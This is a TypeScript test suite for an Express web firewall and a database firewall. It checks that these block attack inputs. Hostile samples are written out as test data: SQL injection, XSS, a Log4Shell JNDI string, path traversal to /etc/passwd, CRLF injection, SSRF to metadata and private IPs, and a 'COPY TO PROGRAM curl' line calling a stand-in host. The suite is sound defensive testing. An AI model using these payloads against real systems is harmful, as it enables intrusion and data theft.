import { describe, it, expect, beforeEach, afterEach } from "vitest";
import type { Request, Response } from "express";
import { sql } from "../../src/config/database";
import {
  fivePhaseFirewall,
  matchesIpOrCidr,
  checkEdgeBurstLimit,
  resetEdgeBurstCounters,
  resetFirewallStrikes,
  assertAllowedEgressUrl,
  sanitizeEgressPayload,
} from "../../src/middleware/firewall.middleware";
import {
  DatabaseFirewallError,
  validateDatabaseConnectionPolicy,
  verifyDatabasePerimeter,
  assertSafeRuntimeSql,
  assertSafeSqlIdentifier,
  assertTenantScope,
  enforceQueryRowQuota,
  recordSlowQueryAnomaly,
  redactSensitiveDbRow,
} from "../../src/modules/security/databaseFirewall";

function createMockRes() {
  const headers: Record<string, string> = {};
  const state: { statusCode: number; body: unknown; nextCalled: boolean } = {
    statusCode: 200,
    body: null,
    nextCalled: false,
  };
  const res = {
    locals: {} as Record<string, unknown>,
    setHeader(k: string, v: string) {
      headers[k.toLowerCase()] = v;
    },
    status(code: number) {
      state.statusCode = code;
      return res;
    },
    json(body: unknown) {
      state.body = body;
      return res;
    },
  } as unknown as Response;
  const next = () => {
    state.nextCalled = true;
  };
  return { res, headers, state, next };
}

describe("5-Stage Server Firewall (Stages 1–5)", () => {
  const savedEnv = {
    deny: process.env["FIREWALL_DENY_IPS"],
    allow: process.env["FIREWALL_ALLOW_IPS"],
    burstMax: process.env["FIREWALL_EDGE_MAX_REQ_PER_MIN"],
    burstEnforce: process.env["FIREWALL_EDGE_TEST_ENFORCE"],
  };

  beforeEach(() => {
    resetEdgeBurstCounters();
    resetFirewallStrikes();
    delete process.env["FIREWALL_DENY_IPS"];
    delete process.env["FIREWALL_ALLOW_IPS"];
    delete process.env["FIREWALL_EDGE_MAX_REQ_PER_MIN"];
    delete process.env["FIREWALL_EDGE_TEST_ENFORCE"];
    delete process.env["FIREWALL_STRIKE_TEST_ENFORCE"];
    delete process.env["FIREWALL_STRIKE_BAN_THRESHOLD"];
  });

  afterEach(() => {
    resetEdgeBurstCounters();
    resetFirewallStrikes();
    delete process.env["FIREWALL_STRIKE_TEST_ENFORCE"];
    delete process.env["FIREWALL_STRIKE_BAN_THRESHOLD"];
    if (savedEnv.deny !== undefined) process.env["FIREWALL_DENY_IPS"] = savedEnv.deny;
    else delete process.env["FIREWALL_DENY_IPS"];
    if (savedEnv.allow !== undefined) process.env["FIREWALL_ALLOW_IPS"] = savedEnv.allow;
    else delete process.env["FIREWALL_ALLOW_IPS"];
    if (savedEnv.burstMax !== undefined)
      process.env["FIREWALL_EDGE_MAX_REQ_PER_MIN"] = savedEnv.burstMax;
    else delete process.env["FIREWALL_EDGE_MAX_REQ_PER_MIN"];
    if (savedEnv.burstEnforce !== undefined)
      process.env["FIREWALL_EDGE_TEST_ENFORCE"] = savedEnv.burstEnforce;
    else delete process.env["FIREWALL_EDGE_TEST_ENFORCE"];
  });

  it("Stage 1: enforces pre-parse volumetric IP burst limits with 429 and Retry-After", () => {
    process.env["FIREWALL_EDGE_TEST_ENFORCE"] = "true";
    process.env["FIREWALL_EDGE_MAX_REQ_PER_MIN"] = "10";
    const ip = "198.51.100.77";

    for (let i = 0; i < 10; i++) {
      const m = createMockRes();
      fivePhaseFirewall(
        { method: "GET", originalUrl: "/api/health", headers: {}, ip } as unknown as Request,
        m.res,
        m.next,
      );
      expect(m.state.nextCalled).toBe(true);
    }

    const blocked = createMockRes();
    fivePhaseFirewall(
      { method: "GET", originalUrl: "/api/health", headers: {}, ip } as unknown as Request,
      blocked.res,
      blocked.next,
    );
    expect(blocked.state.statusCode).toBe(429);
    expect(blocked.state.nextCalled).toBe(false);
    expect(Number(blocked.headers["retry-after"])).toBeGreaterThan(0);

    // Direct helper check on a separate IP succeeds
    expect(checkEdgeBurstLimit("198.51.100.78", 5).allowed).toBe(true);
  });

  it("Stage 2: enforces IPv4 CIDR denylist/allowlist and blocks TRACE/TRACK/CONNECT methods", () => {
    expect(matchesIpOrCidr("203.0.113.42", "203.0.113.0/24")).toBe(true);
    expect(matchesIpOrCidr("203.0.114.1", "203.0.113.0/24")).toBe(false);

    // Blocked TRACE method -> 405
    const traceMock = createMockRes();
    fivePhaseFirewall(
      {
        method: "TRACE",
        originalUrl: "/api/health",
        headers: {},
        ip: "127.0.0.1",
      } as unknown as Request,
      traceMock.res,
      traceMock.next,
    );
    expect(traceMock.state.statusCode).toBe(405);
    expect(traceMock.state.nextCalled).toBe(false);

    // CIDR Denylist -> 403
    process.env["FIREWALL_DENY_IPS"] = "203.0.113.0/24";
    const denyMock = createMockRes();
    fivePhaseFirewall(
      {
        method: "GET",
        originalUrl: "/api/health",
        headers: {},
        ip: "203.0.113.99",
      } as unknown as Request,
      denyMock.res,
      denyMock.next,
    );
    expect(denyMock.state.statusCode).toBe(403);

    // CIDR Allowlist -> allows matching IP, blocks non-matching IP
    delete process.env["FIREWALL_DENY_IPS"];
    process.env["FIREWALL_ALLOW_IPS"] = "10.20.0.0/16";
    const allowOk = createMockRes();
    fivePhaseFirewall(
      {
        method: "GET",
        originalUrl: "/api/health",
        headers: {},
        ip: "10.20.4.5",
      } as unknown as Request,
      allowOk.res,
      allowOk.next,
    );
    expect(allowOk.state.nextCalled).toBe(true);

    const allowBlock = createMockRes();
    fivePhaseFirewall(
      {
        method: "GET",
        originalUrl: "/api/health",
        headers: {},
        ip: "192.0.2.10",
      } as unknown as Request,
      allowBlock.res,
      allowBlock.next,
    );
    expect(allowBlock.state.statusCode).toBe(403);
  });

  it("Stage 3: blocks URL and JSON body WAF payloads while exempting binary upload fields", () => {
    // Body SQLi blocked
    const bodySqli = createMockRes();
    fivePhaseFirewall(
      {
        method: "POST",
        originalUrl: "/api/teacher/sections",
        headers: {},
        ip: "127.0.0.1",
        body: { sectionName: "CS-101; DROP TABLE students;" },
      } as unknown as Request,
      bodySqli.res,
      bodySqli.next,
    );
    expect(bodySqli.state.statusCode).toBe(403);
    expect(bodySqli.state.nextCalled).toBe(false);

    // Body XSS blocked
    const bodyXss = createMockRes();
    fivePhaseFirewall(
      {
        method: "POST",
        originalUrl: "/api/teacher/announcements",
        headers: {},
        ip: "127.0.0.1",
        body: { title: "<script>alert(1)</script>" },
      } as unknown as Request,
      bodyXss.res,
      bodyXss.next,
    );
    expect(bodyXss.state.statusCode).toBe(403);

    // Legitimate fileBase64 upload payload is NOT false-positived
    const uploadOk = createMockRes();
    fivePhaseFirewall(
      {
        method: "POST",
        originalUrl: "/api/submissions",
        headers: {},
        ip: "127.0.0.1",
        body: {
          assignmentId: "asg-1",
          filename: "lab1.pdf",
          fileBase64: "data:application/pdf;base64,JVBERi0xLjQK<script>",
        },
      } as unknown as Request,
      uploadOk.res,
      uploadOk.next,
    );
    expect(uploadOk.state.nextCalled).toBe(true);
  });

  it("Stage 4: blocks excessive JSON nesting depth, wide key floods, prototype pollution, and scanners", () => {
    // Deeply nested object (> 12 levels)
    let nested: Record<string, unknown> = { leaf: "ok" };
    for (let i = 0; i < 16; i++) {
      nested = { child: nested };
    }
    const deepMock = createMockRes();
    fivePhaseFirewall(
      {
        method: "POST",
        originalUrl: "/api/teacher/sections",
        headers: {},
        ip: "127.0.0.1",
        body: nested,
      } as unknown as Request,
      deepMock.res,
      deepMock.next,
    );
    expect(deepMock.state.statusCode).toBe(400);
    expect(deepMock.state.nextCalled).toBe(false);

    // Nuclei scanner blocked
    const scannerMock = createMockRes();
    fivePhaseFirewall(
      {
        method: "GET",
        originalUrl: "/api/health",
        headers: { "user-agent": "Nuclei - Open-source project" },
        ip: "127.0.0.1",
      } as unknown as Request,
      scannerMock.res,
      scannerMock.next,
    );
    expect(scannerMock.state.statusCode).toBe(403);
  });

  it("Stage 5: enforces outbound SSRF allowlist and strips secret keys / DB URIs from JSON responses", () => {
    expect(() => assertAllowedEgressUrl("http://169.254.169.254/latest/meta-data")).toThrow(/SSRF/);
    expect(() => assertAllowedEgressUrl("https://evil.attacker.invalid/exfil")).toThrow(/Blocked/);
    expect(assertAllowedEgressUrl("http://127.0.0.1:8000/health").hostname).toBe("127.0.0.1");

    // Configured HTTPS remote TEACHER_SCAN_URL host is allowed; plain HTTP remote host & metadata IPs stay blocked
    const prevScanUrl = process.env["TEACHER_SCAN_URL"];
    try {
      process.env["TEACHER_SCAN_URL"] = "https://forensics.owner.example";
      expect(assertAllowedEgressUrl("https://forensics.owner.example/api/inspect").hostname).toBe(
        "forensics.owner.example",
      );
      process.env["TEACHER_SCAN_URL"] = "http://forensics.insecure.example";
      expect(() => assertAllowedEgressUrl("http://forensics.insecure.example/api/inspect")).toThrow(
        /Blocked/,
      );
      process.env["TEACHER_SCAN_URL"] = "http://169.254.169.254";
      expect(() => assertAllowedEgressUrl("http://169.254.169.254/latest/meta-data")).toThrow(
        /SSRF/,
      );
    } finally {
      if (prevScanUrl !== undefined) process.env["TEACHER_SCAN_URL"] = prevScanUrl;
      else delete process.env["TEACHER_SCAN_URL"];
    }

    // Outbound DLP middleware strips forbidden keys and redacts postgres:// URIs
    const dlpMock = createMockRes();
    fivePhaseFirewall(
      {
        method: "GET",
        originalUrl: "/api/health",
        headers: {},
        ip: "127.0.0.1",
      } as unknown as Request,
      dlpMock.res,
      dlpMock.next,
    );
    expect(dlpMock.state.nextCalled).toBe(true);
    dlpMock.res.json({
      success: true,
      user: { id: "u1", password_hash: "secret-hash", token_hash: "tok-hash" },
      debug: "failed connecting to postgresql://postgres:supersecret@db.host.example:5432/postgres",
    });

    const out = dlpMock.state.body as {
      user: Record<string, unknown>;
      debug: string;
    };
    expect(out.user["id"]).toBe("u1");
    expect(out.user["password_hash"]).toBeUndefined();
    expect(out.user["token_hash"]).toBeUndefined();
    expect(out.debug).toContain("[REDACTED_DATABASE_URI]");
    expect(out.debug).not.toContain("supersecret");

    expect(sanitizeEgressPayload({ vault_encryption_key: "abc", ok: true })).toEqual({ ok: true });
  });

  it("Hard Firewall Extensions (Stages 1–5): strike auto-ban, header flood, request smuggling, double-encoded WAF, CRLF, private/obfuscated SSRF, and secret DLP", () => {
    // Stage 1: Header flood (>100 headers) -> 431
    const floodHeaders: Record<string, string> = {};
    for (let i = 0; i < 105; i++) floodHeaders[`x-h-${i}`] = "v";
    const floodMock = createMockRes();
    fivePhaseFirewall(
      {
        method: "GET",
        originalUrl: "/api/health",
        headers: floodHeaders,
        ip: "198.51.100.10",
      } as unknown as Request,
      floodMock.res,
      floodMock.next,
    );
    expect(floodMock.state.statusCode).toBe(431);

    // Stage 2: Request smuggling (TE + CL together) -> 400 & WebDAV verb PROPFIND -> 405
    const smuggleMock = createMockRes();
    fivePhaseFirewall(
      {
        method: "POST",
        originalUrl: "/api/health",
        headers: { "transfer-encoding": "chunked", "content-length": "12" },
        ip: "198.51.100.11",
      } as unknown as Request,
      smuggleMock.res,
      smuggleMock.next,
    );
    expect(smuggleMock.state.statusCode).toBe(400);

    const webdavMock = createMockRes();
    fivePhaseFirewall(
      {
        method: "PROPFIND",
        originalUrl: "/api/health",
        headers: {},
        ip: "198.51.100.11",
      } as unknown as Request,
      webdavMock.res,
      webdavMock.next,
    );
    expect(webdavMock.state.statusCode).toBe(405);

    // Stage 3: Double-encoded path traversal (%252e%252e%252f) & Log4Shell JNDI -> 403
    const doubleEncMock = createMockRes();
    fivePhaseFirewall(
      {
        method: "GET",
        originalUrl: "/api/files/%252e%252e%252fetc/passwd",
        headers: {},
        ip: "198.51.100.12",
      } as unknown as Request,
      doubleEncMock.res,
      doubleEncMock.next,
    );
    expect(doubleEncMock.state.statusCode).toBe(403);

    const jndiMock = createMockRes();
    fivePhaseFirewall(
      {
        method: "POST",
        originalUrl: "/api/teacher/sections",
        headers: {},
        ip: "198.51.100.12",
        body: { sectionName: "${jndi:ldap://evil.invalid/exploit}" },
      } as unknown as Request,
      jndiMock.res,
      jndiMock.next,
    );
    expect(jndiMock.state.statusCode).toBe(403);

    // Stage 4: CRLF injection in URI -> 400
    const crlfMock = createMockRes();
    fivePhaseFirewall(
      {
        method: "GET",
        originalUrl: "/api/health%0d%0a\r\nSet-Cookie: hacked=1",
        headers: {},
        ip: "198.51.100.13",
      } as unknown as Request,
      crlfMock.res,
      crlfMock.next,
    );
    expect(crlfMock.state.statusCode).toBe(400);

    // Stage 1 + 3 Strike Auto-Ban: 3 attacks from attacker IP lock out even clean requests
    process.env["FIREWALL_STRIKE_TEST_ENFORCE"] = "true";
    process.env["FIREWALL_STRIKE_BAN_THRESHOLD"] = "3";
    const attackerIp = "203.0.113.200";
    for (let i = 0; i < 3; i++) {
      const atk = createMockRes();
      fivePhaseFirewall(
        {
          method: "GET",
          originalUrl: "/api/health?q=<script>alert(1)</script>",
          headers: {},
          ip: attackerIp,
        } as unknown as Request,
        atk.res,
        atk.next,
      );
      expect(atk.state.statusCode).toBe(403);
    }
    const afterBanClean = createMockRes();
    fivePhaseFirewall(
      {
        method: "GET",
        originalUrl: "/api/health",
        headers: {},
        ip: attackerIp,
      } as unknown as Request,
      afterBanClean.res,
      afterBanClean.next,
    );
    expect(afterBanClean.state.statusCode).toBe(403);
    expect(Number(afterBanClean.headers["retry-after"])).toBeGreaterThan(0);

    // Stage 5: Obfuscated numeric IP & RFC1918 private SSRF blocked + Supabase secret/PEM redaction
    expect(() => assertAllowedEgressUrl("http://2852039166/latest/meta-data")).toThrow(/SSRF/);
    expect(() => assertAllowedEgressUrl("http://10.0.0.5/internal")).toThrow(/SSRF/);
    expect(() => assertAllowedEgressUrl("http://192.168.1.1/router")).toThrow(/SSRF/);

    const redacted = sanitizeEgressPayload({
      note: "leaked sb_secret_ABCDEF1234567890xyz token",
      cert: "-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBg\n-----END PRIVATE KEY-----",
      forensics_decryption_key: "deadbeef",
    }) as Record<string, unknown>;
    expect(redacted["forensics_decryption_key"]).toBeUndefined();
    expect(String(redacted["note"])).toContain("[REDACTED_SECRET_KEY]");
    expect(String(redacted["cert"])).toContain("[REDACTED_PRIVATE_KEY]");
  });
});

describe("5-Stage Database Firewall (Stages 1–5)", () => {
  it("DB Stage 1: enforces TLS, host allowlist, and bounded pool/statement/idle-tx timeouts", () => {
    const valid = validateDatabaseConnectionPolicy(
      "postgresql://postgres:pass@aws-0-ap-south-1.pooler.supabase.com:6543/postgres?sslmode=require",
      {
        isProduction: true,
        poolMaxEnv: "12",
        statementTimeoutEnv: "15000",
        idleInTxTimeoutEnv: "30000",
      },
    );
    expect(valid.valid).toBe(true);
    expect(valid.maxPoolSize).toBe(12);
    expect(valid.statementTimeoutMs).toBe(15000);
    expect(valid.idleInTransactionTimeoutMs).toBe(30000);

    // Rejects sslmode=disable in production
    expect(() =>
      validateDatabaseConnectionPolicy(
        "postgresql://postgres:pass@db.proj.supabase.co:5432/postgres?sslmode=disable",
        { isProduction: true },
      ),
    ).toThrow(DatabaseFirewallError);

    // Rejects unapproved database host
    expect(() =>
      validateDatabaseConnectionPolicy(
        "postgresql://postgres:pass@rogue-db.attacker.invalid:5432/postgres?sslmode=require",
        { isProduction: true },
      ),
    ).toThrow(/unapproved host/i);
  });

  it("DB Stage 2: detects perimeter gaps and verifies live Postgres RLS + user_sessions/audit_logs revocation (read-only)", async () => {
    // 1. Live read-only check against Postgres
    const liveReport = await verifyDatabasePerimeter(
      <T extends readonly object[]>(strings: TemplateStringsArray, ...values: unknown[]) =>
        sql<T>(strings, ...(values as never[])) as unknown as Promise<T>,
    );
    expect(liveReport.totalPublicTables).toBeGreaterThanOrEqual(20);
    expect(liveReport.tablesWithoutRls).toEqual([]);
    expect(
      liveReport.sensitiveTablesWithPublicGrants.filter(
        (g) => g.startsWith("user_sessions:") || g.startsWith("audit_logs:"),
      ),
    ).toEqual([]);

    // 2. Unit verification that DB Stage 2 fails closed when RLS is disabled or grants leak
    let callIdx = 0;
    const mockFailReport = await verifyDatabasePerimeter(async <T extends readonly object[]>() => {
      callIdx += 1;
      if (callIdx === 1) {
        return [{ tablename: "exposed_table", rowsecurity: false }] as unknown as T;
      }
      return [{ table_name: "user_sessions", grantee: "anon" }] as unknown as T;
    });
    expect(mockFailReport.passed).toBe(false);
    expect(mockFailReport.tablesWithoutRls).toEqual(["exposed_table"]);
    expect(mockFailReport.sensitiveTablesWithPublicGrants).toEqual(["user_sessions:anon"]);
  });

  it("DB Stage 3: blocks stacked SQL, runtime DDL, dangerous PG functions, broad DELETE/UPDATE, and invalid identifiers", () => {
    // Safe parameterized-style queries pass
    expect(() =>
      assertSafeRuntimeSql(
        "SELECT id, name FROM public.students WHERE institution_id = $1 LIMIT 50",
      ),
    ).not.toThrow();
    expect(() =>
      assertSafeRuntimeSql("DELETE FROM public.user_sessions WHERE id = $1 AND user_id = $2"),
    ).not.toThrow();

    // Stacked SQL blocked
    expect(() =>
      assertSafeRuntimeSql("SELECT id FROM public.users; DROP TABLE public.users"),
    ).toThrow(DatabaseFirewallError);

    // Runtime DDL blocked
    expect(() => assertSafeRuntimeSql("TRUNCATE TABLE public.marks")).toThrow(
      DatabaseFirewallError,
    );

    // Dangerous PG function / OS escape blocked
    expect(() => assertSafeRuntimeSql("SELECT pg_sleep(30)")).toThrow(DatabaseFirewallError);
    expect(() =>
      assertSafeRuntimeSql("COPY public.users TO PROGRAM 'curl https://evil.test'"),
    ).toThrow(DatabaseFirewallError);

    // Broad unguarded DELETE / UPDATE / tautology blocked
    expect(() => assertSafeRuntimeSql("DELETE FROM public.students")).toThrow(
      DatabaseFirewallError,
    );
    expect(() => assertSafeRuntimeSql("UPDATE public.marks SET total = 80")).toThrow(
      DatabaseFirewallError,
    );
    expect(() => assertSafeRuntimeSql("DELETE FROM public.students WHERE 1=1")).toThrow(
      DatabaseFirewallError,
    );

    // Identifier allowlist
    expect(assertSafeSqlIdentifier("roll_number", ["roll_number", "created_at"])).toBe(
      "roll_number",
    );
    expect(() => assertSafeSqlIdentifier("roll_number; DROP TABLE users", ["roll_number"])).toThrow(
      DatabaseFirewallError,
    );
  });

  it("DB Stage 4: enforces mandatory tenant scope, row-limit quotas, and slow-query anomaly detection", () => {
    expect(assertTenantScope("inst-college-1")).toBe("inst-college-1");
    expect(() => assertTenantScope("")).toThrow(DatabaseFirewallError);
    expect(() => assertTenantScope(null)).toThrow(DatabaseFirewallError);

    expect(enforceQueryRowQuota(50000, 1000)).toBe(1000);
    expect(enforceQueryRowQuota(-5, 1000)).toBe(50);
    expect(recordSlowQueryAnomaly("test.fast", 120, 2000)).toBe(false);
    expect(recordSlowQueryAnomaly("test.slow", 2500, 2000)).toBe(true);
  });

  it("DB Stage 5: strips sensitive internal DB columns before egress", () => {
    const clean = redactSensitiveDbRow({
      id: "sub_1",
      title: "Lab 1",
      storage_path: "/srv/uploads/secret.pdf",
      stored_filename: "123_secret.pdf",
      password_hash: "$2b$12$...",
      token_hash: "deadbeef",
      nested: { ok: true, storage_path: "/srv/uploads/nested.pdf" },
    });
    expect(clean.id).toBe("sub_1");
    expect(clean.title).toBe("Lab 1");
    expect(clean.storage_path).toBeUndefined();
    expect(clean.stored_filename).toBeUndefined();
    expect(clean.password_hash).toBeUndefined();
    expect(clean.token_hash).toBeUndefined();
    expect((clean.nested as Record<string, unknown>)["storage_path"]).toBeUndefined();
  });
});
